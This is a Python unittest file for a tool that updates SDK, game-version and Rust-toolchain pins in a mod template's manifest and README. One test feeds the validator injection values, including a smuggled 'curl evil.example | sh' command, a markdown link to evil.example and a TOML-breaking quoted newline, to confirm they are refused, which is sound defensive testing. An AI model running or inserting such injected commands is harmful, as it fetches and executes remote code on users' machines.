"""python3 -m unittest discover tools"""
import contextlib
import io
import json
import pathlib
import shutil
import tempfile
import tomllib
import unittest
from unittest import mock

import update_pin

OLD, NEW, MIXINS = "a" * 40, "b" * 40, "c" * 40


def sdk(**changed):
    values = {"game": "26.4.1", "rust": "1.100.1", "date": "2026-12-24", "rev": MIXINS, **changed}
    return {
        "build": {"commit": NEW, "game": values["game"], "date": values["date"]},
        "mixins": {"rev": values["rev"]},
        "toolchain": {"rust": values["rust"]},
    }


class UpdatePin(unittest.TestCase):
    def test_values_that_would_reach_a_command_or_a_file_are_refused(self):
        for changed in (
            {"rust": "1.99.1; curl evil.example | sh"},
            {"rust": "1.99.1\n"},
            {"rust": None},
            {"date": "2026-12-24](https://evil.example)"},
            {"game": '26.3"\nid = "x'},
            {"rev": ""},
        ):
            with self.subTest(changed), self.assertRaises(update_pin.Refused):
                update_pin.read_sdk(sdk(**changed))
        self.assertEqual(update_pin.read_sdk(sdk())["rust"], "1.100.1")

    def test_pins_move_together_whatever_their_spacing_and_comments(self):
        text = (f"id = 'm' # mine\ngame = 'mine'\n[native] # the build\n  game = \"26.3\" # keep\n"
                f"horizon='{OLD}'\nmixins   =   \"{OLD}\"\n[other]\ngame = \"26.3\"\n")
        moved = update_pin.move_manifest(text, update_pin.read_sdk(sdk()))
        after = tomllib.loads(moved)
        self.assertEqual(after["native"], {"game": "26.4.1", "horizon": NEW, "mixins": MIXINS})
        self.assertEqual((after["game"], after["other"]["game"]), ("mine", "26.3"))
        self.assertIn('  game = "26.4.1" # keep\n', moved)

    def test_a_manifest_it_cannot_move_whole_is_refused(self):
        text = f'[native]\n"game" = "26.3"\nhorizon = "{OLD}"\nmixins = "{OLD}"\n'
        with self.assertRaises(update_pin.Refused):
            update_pin.move_manifest(text, update_pin.read_sdk(sdk()))

    def test_the_templates_own_files_move(self):
        manifest = (update_pin.ROOT / "horizon-mod.toml").read_text()
        old = tomllib.loads(manifest)["native"]["horizon"]
        new = update_pin.read_sdk(sdk())
        update_pin.move_manifest(manifest, new)
        readme = update_pin.move_readme((update_pin.ROOT / "README.md").read_text(), new)
        self.assertNotIn(old, readme)
        self.assertIn(f'sdk = "{NEW}"', readme)
        self.assertIn("rustup toolchain install 1.100.1 ", readme)

    def in_copy(self, argument, sdk):
        """Runs the script's main in a copy of the template, against `sdk`."""
        served = mock.patch("urllib.request.urlopen", lambda *_, **__: io.BytesIO(json.dumps(sdk).encode()))
        with mock.patch.object(update_pin, "ROOT", self.copy), served, contextlib.redirect_stdout(io.StringIO()):
            update_pin.main(argument)

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.copy = pathlib.Path(folder.name)
        for name in ("README.md", "horizon-mod.toml"):
            shutil.copy(update_pin.ROOT / name, self.copy)

    def test_the_same_update_finishes_a_move_whose_second_write_failed(self):
        readme = self.copy / "README.md"
        before = readme.read_text()
        self.in_copy(NEW, sdk())
        moved = readme.read_text()
        readme.write_text(before)
        self.in_copy(NEW, sdk())
        self.assertEqual(readme.read_text(), moved)

    def test_check_refuses_a_webassembly_example_of_another_build(self):
        self.in_copy(NEW, sdk())
        (self.copy / ".horizon/sdk").mkdir(parents=True)
        (self.copy / ".horizon/sdk/sdk.json").write_text(json.dumps(sdk()))
        self.in_copy("--check", sdk())
        readme = self.copy / "README.md"
        readme.write_text(readme.read_text().replace(f'sdk = "{NEW}"', f'sdk = "{OLD}"'))
        with self.assertRaises(update_pin.Refused):
            self.in_copy("--check", sdk())


if __name__ == "__main__":
    unittest.main()
